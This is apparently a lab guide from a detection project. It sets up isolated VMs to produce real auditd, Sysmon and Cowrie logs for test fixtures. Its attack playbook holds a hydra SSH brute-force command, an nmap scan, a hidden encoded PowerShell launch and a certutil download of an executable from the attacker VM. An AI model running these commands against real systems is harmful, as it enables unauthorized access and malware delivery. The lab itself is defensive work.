# Lab: reproducing the scenario with real logs

The shipped fixture mirrors this sequence, so the demo never depends on a VM.

## Topology

```
VMware host-only network 192.168.120.0/24
  kali     192.168.120.10   attacker (Kali 2025.3 installer ISO on D:)
  linux    192.168.120.20   Ubuntu, auditd + sshd
  win      192.168.120.30   Windows Server, Sysmon
  honeypot 192.168.120.40   Cowrie (pip install cowrie, no Docker needed)
```

## Steps

1. Create the VMs in VMware Workstation, attach them to a **host-only** network
   (never bridged).
2. Linux: `apt install auditd`, add a rule for `sshd` auth events, enable JSON
   output.
3. Windows: install Sysmon with `sysmon -accepteula -i sysmonconfig.xml` and
   export events to JSON.
4. Honeypot: `pip install cowrie`, run on port 2222 with JSON logging.
5. From Kali, run the playbook below, then copy logs into
   `data/fixtures/` in the same line formats.

## Attack playbook (lab only)

```bash
# stage 1 - credential attack
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://192.168.120.20 -t 4 -V

# stage 2 - discovery
nmap -p 21-45 192.168.120.40

# stage 3 - payload
# on the Windows host, simulate the encoded PowerShell:
powershell -nop -w hidden -enc <base64>
certutil -urlcache -split -f http://192.168.120.10/p.exe C:\Temp\p.exe
```

## Capture checklist

- auditd: `/var/log/audit/audit.log`
- Sysmon: Event Viewer → export EventID 1, 3, 11, 22 as JSON
- Cowrie: `var/log/cowrie/cowrie.json`

Drop them in `data/fixtures/` and run `python -m app.cli seed` only if you want
the generated set; otherwise load your own file with:

```powershell
.\.venv\Scripts\python.exe -c "from app.ingest.loader import load_file; print(load_file('data/fixtures/capture.jsonl', reset=True))"
```
